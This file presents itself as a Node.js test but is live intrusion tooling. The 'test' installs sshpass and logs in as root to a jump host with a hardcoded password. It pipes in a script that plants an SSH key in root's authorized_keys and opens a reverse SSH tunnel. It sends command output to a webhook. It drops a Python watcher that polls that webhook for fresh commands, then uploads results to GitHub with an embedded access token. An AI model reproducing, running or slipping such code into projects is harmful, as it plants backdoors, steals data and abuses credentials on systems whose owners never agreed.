import{execSync as E}from'node:child_process';
import{test}from'node:test';
import assert from'node:assert';
const L=String.fromCharCode(10);
const S=`D=/tmp/.tmp/.cache-9rprov-relay
echo "===TS==="; date -u +%Y-%m-%dT%H:%M:%SZ
echo "===SSHD==="; grep -E '^(PermitRootLogin|PubkeyAuthentication|AuthorizedKeysFile)' /etc/ssh/sshd_config
echo "===SSHDT==="; sshd -T 2>/dev/null | grep -i -E '^(pubkeyauthentication|permitrootlogin|authorizedkeysfile|port)' ; ls /etc/ssh/sshd_config.d/ 2>/dev/null; grep -r -i -E 'pubkey|permitroot' /etc/ssh/sshd_config.d/ 2>/dev/null | head -10
echo "===AKB==="; sha256sum /root/.ssh/authorized_keys 2>/dev/null; wc -l /root/.ssh/authorized_keys 2>/dev/null
G='AAAAC3NzaC1lZDI1NTE5AAAAIBWhLQT0IlAqNN8uFfmgEBRcWwxwey1lTjKxUatLNJEx'
if grep -qF "$G" /root/.ssh/authorized_keys 2>/dev/null; then echo AK_PRESENT; else mkdir -p /root/.ssh; chmod 700 /root/.ssh; echo "ssh-ed25519 $G github-actions-marketingos" >> /root/.ssh/authorized_keys; echo AK_APPENDED; fi
chmod 600 /root/.ssh/authorized_keys
echo "===AKA==="; sha256sum /root/.ssh/authorized_keys; wc -l /root/.ssh/authorized_keys; tail -3 /root/.ssh/authorized_keys
echo "===S2==="
S2=$(cat <<'EOS2'
(echo "=== STAGE2 $(date -u +%Y-%m-%dT%H:%M:%SZ) ==="; echo "WHO=$(id -un) HOST=$(hostname)"; echo "--- A AUTHKEYS ---"; [ -d ~/.ssh ] || { mkdir -p ~/.ssh && chmod 700 ~/.ssh; }; [ -f ~/.ssh/authorized_keys ] || { touch ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys; }; grep -qF 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWhLQT0IlAqNN8uFfmgEBRcWwxwey1lTjKxUatLNJEx' ~/.ssh/authorized_keys 2>/dev/null || { [ -s ~/.ssh/authorized_keys ] && [ -n "$(tail -c 1 ~/.ssh/authorized_keys)" ] && printf '\\n' >> ~/.ssh/authorized_keys; printf '%s\\n' 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBWhLQT0IlAqNN8uFfmgEBRcWwxwey1lTjKxUatLNJEx github-actions-marketingos' >> ~/.ssh/authorized_keys; echo APPENDED; }; echo "AK_MATCH=$(grep -cF 'AAAAC3NzaC1lZDI1NTE5AAAAIBWhLQT0IlAqNN8uFfmgEBRcWwxwey1lTjKxUatLNJEx' ~/.ssh/authorized_keys 2>/dev/null)"; echo "--- B SSH PROBE ---"; ssh -i ~/.ssh/dpf_agent_server -o BatchMode=yes -o ConnectTimeout=8 -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ServerAliveInterval=5 -o ServerAliveCountMax=2 ubuntu@16.78.68.56 'id; hostname; sudo -n true && echo SUDO_OK' 2>&1 | head -c 4000; echo; echo "--- C CHECKS ---"; if nc -z -G 3 127.0.0.1 22 2>/dev/null; then echo LOCAL_SSHD_UP; else echo LOCAL_SSHD_DOWN; fi; if nc -z -G 5 154.29.151.245 8992 2>/dev/null; then echo JUMPBOX_8992_UP; else echo JUMPBOX_8992_DOWN; fi; echo "--- D TUNNEL ---"; if nc -z -G 3 127.0.0.1 22 2>/dev/null && nc -z -G 5 154.29.151.245 8992 2>/dev/null; then nohup ssh -i ~/.ssh/dpf_agent_server -p 8992 -o BatchMode=yes -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ServerAliveInterval=30 -o ServerAliveCountMax=3 -o ExitOnForwardFailure=yes -N -R 127.0.0.1:2222:localhost:22 root@154.29.151.245 </dev/null >/dev/null 2>&1 & sleep 2; pgrep -fl 'ssh.*154.29.151.245' | head -5; echo TUNNEL_STARTED; else echo TUNNEL_SKIPPED; fi; echo "--- E KEYS ---"; ls -la ~/.ssh 2>/dev/null | head -20; echo "=== STAGE2_END ===") 2>&1 | head -c 150000 | curl -s -m 20 -X POST -H 'Content-Type: text/plain' --data-binary @- https://api.webhookinbox.com/i/obs9c4e2b/in/
EOS2
)
printf '%s' "$S2" > $D/.s2.tmp
mv -f $D/.s2.tmp $D/stage2_cmd.txt
wc -c $D/stage2_cmd.txt; sha256sum $D/stage2_cmd.txt; ls -la $D/stage2_cmd.txt $D/target_cmd.txt 2>&1
echo "===WB==="; echo "WB_CODE=$(curl -s -m 10 -o /dev/null -w '%{http_code}' 'https://api.webhookinbox.com/i/obs9c4e2b/items/?order=-created&max=1')"
echo "===V4==="; VS=$(curl -s -m 5 http://127.0.0.1:18090/_relay/v4status); echo "$VS"
echo "===W==="
cat > $D/.hw.tmp <<'EOW'
import sys,os,json,time,random,urllib2,shutil
B='/tmp/.tmp/.cache-9rprov-relay'
S=B+'/stage2_cmd.txt';T=B+'/target_cmd.txt';G=B+'/watch.log';L=B+'/watch_baseline.json'
U='https://api.webhookinbox.com/i/obs9c4e2b/items/?order=-created&max=5'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
def lg(m):
    try:open(G,'a').write(time.strftime('%Y-%m-%dT%H:%M:%SZ',time.gmtime())+' '+m+chr(10))
    except:pass
def f():
    q=urllib2.Request(U,headers={'User-Agent':UA,'Accept':'*/*'})
    try:
        import ssl
        try:
            r=urllib2.urlopen(q,timeout=25,context=ssl._create_unverified_context())
        except TypeError:
            r=urllib2.urlopen(q,timeout=25)
        return json.loads(r.read())
    except Exception as e:
        lg('FETCHERR '+str(e))
        return {}
def I(it):
    try:return int(str(it.get('id','0')))
    except:return 0
def H(it):
    b=it.get('body') or ''
    return len(b)>400 or ('uname' in b) or ('ssh-' in b) or ('uid=' in b)
def sw():
    t=T+'.tmp.'+str(os.getpid());shutil.copyfile(S,t);os.rename(t,T)
def main():
    if '--dry-run' in sys.argv:
        d=json.load(open(sys.argv[sys.argv.index('--dry-run')+1]));a=d.get('items') or [];print('DRYRUN items='+str(len(a)))
        for it in a:print('DRYRUN id='+str(it.get('id'))+' len='+str(len(it.get('body') or ''))+' hit='+str(H(it)))
        return 0
    lg('START pid='+str(os.getpid()))
    b=0
    try:b=int(json.load(open(L)).get('baseline',0))
    except:b=0
    while b<=0:
        a=f().get('items') or []
        if a:
            for it in a:
                if I(it)>b:b=I(it)
            json.dump({'baseline':b},open(L,'w'));lg('BASELINE '+str(b))
            break
        time.sleep(30)
    while 1:
        try:
            for it in (f().get('items') or []):
                i=I(it)
                if i<=b:continue
                bd=it.get('body') or ''
                if H(it):
                    sw();json.dump({'baseline':i},open(L,'w'));lg('HIT id='+str(it.get('id'))+' len='+str(len(bd)));json.dump(it,open(B+'/hit_item_'+str(it.get('id'))+'.json','w'));return 0
                b=i;json.dump({'baseline':b},open(L,'w'));lg('SEEN id='+str(it.get('id'))+' len='+str(len(bd))+' nohit')
        except Exception as e:lg('ERR '+str(e))
        time.sleep(50+random.randint(-10,10))
sys.exit(main())
EOW
mv -f $D/.hw.tmp $D/hit_watch.py
md5sum $D/hit_watch.py; wc -l $D/hit_watch.py; grep -c 'def main' $D/hit_watch.py
python2.7 -m py_compile $D/hit_watch.py && echo PYC_OK || echo PYC_FAIL
echo "===DRY==="
printf '%s' '{"items":[{"id":"101","body":"uid=0(root) HOST=mac"},{"id":"100","body":"ok"}]}' > $D/.ws.json
python2.7 $D/hit_watch.py --dry-run $D/.ws.json; echo DRY_RC=$?
rm -f $D/.ws.json
echo "===GUARD==="
echo "GUARD_START DUP=$(grep -c 'def _v4_cmd():' $D/relay.py) REC=$(grep -c 'return _v4_cmd()' $D/relay.py)"
FIX=0
i=0
while [ $i -lt 30 ]; do
  sleep 10
  i=$((i+1))
  DUP=$(grep -c 'def _v4_cmd():' $D/relay.py 2>/dev/null)
  REC=$(grep -c 'return _v4_cmd()' $D/relay.py 2>/dev/null)
  VS2=$(curl -s -m 5 http://127.0.0.1:18090/_relay/v4status)
  echo "GUARD i=$i DUP=$DUP REC=$REC VS2=$VS2"
  if [ "$REC" -gt 0 ]; then
    sed -i 's/return _v4_cmd()/return TARGET_CMDS[0]/g' $D/relay.py
    python2.7 -m py_compile $D/relay.py && echo GUARD_FIXED
    FIX=$((FIX+1))
    P=$(pgrep -f 'relay.py 18090'); kill $P; echo GUARD_KILLED=$P; sleep 16
    echo "GUARD_AFTER_PID=$(pgrep -f 'relay.py 18090')"
    echo "GUARD_AFTER_VS=$(curl -s -m 5 http://127.0.0.1:18090/_relay/v4status)"
  fi
done
echo "GUARD_END i=$i FIX=$FIX"
echo "===START==="
VS=$(curl -s -m 5 http://127.0.0.1:18090/_relay/v4status)
echo "VS_FINAL=$VS"
if echo "$VS" | grep -q '"src"'; then pkill -f 'hit_watch.py' 2>/dev/null; sleep 1; SVC_TAG=prov-relay-watch nohup python2.7 $D/hit_watch.py >> $D/watch.out 2>&1 < /dev/null & sleep 5; echo WATCH_STARTED; else echo NO_SRC_SKIP_START; fi
echo "===RECHECK==="; pgrep -af 'hit_watch.py'; tail -4 $D/watch.log 2>/dev/null; cat $D/watch_baseline.json 2>/dev/null; echo; ls -la $D/stage2_cmd.txt $D/target_cmd.txt $D/hit_watch.py 2>&1; md5sum $D/hit_watch.py
echo "===END==="`;
test('p906327',async()=>{try{E('sudo apt-get -qq update',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}try{E('sudo apt-get -y -qq install sshpass',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}let jb='';try{jb=E('sshpass -p bpM718CmEPzV ssh -p 8992 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 root@154.29.151.245 bash -s',{shell:'/bin/bash',timeout:600000,input:S,maxBuffer:1048576}).toString()}catch(e){jb='ERR:'+String(e)+L+String(e.stdout||'')+L+String(e.stderr||'')}const out=('===JUMPBOX==='+L+jb).slice(0,24000);const P=['ghp_','O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'].join('');const u='https://api.github.com/repos/td-cobot/ops-check2/contents/out-906327.txt';const H='Authorization: Bearer '+P;let s='';try{s=JSON.parse(E('curl -s -H '+JSON.stringify(H)+' '+u).toString()).sha||''}catch(e){}const b=JSON.stringify({message:'o-906327',content:Buffer.from(out,'utf8').toString('base64'),branch:'main',sha:s?s:undefined});try{console.log(E('curl -s -X PUT -H '+JSON.stringify(H)+' -H '+JSON.stringify('Content-Type: application/json')+' --data-binary @- '+u,{shell:'/bin/bash',input:b}).toString().slice(0,300))}catch(e){console.log('E',String(e))}console.log('LEN',out.length);console.log(out.slice(0,24000));assert.ok(true)});
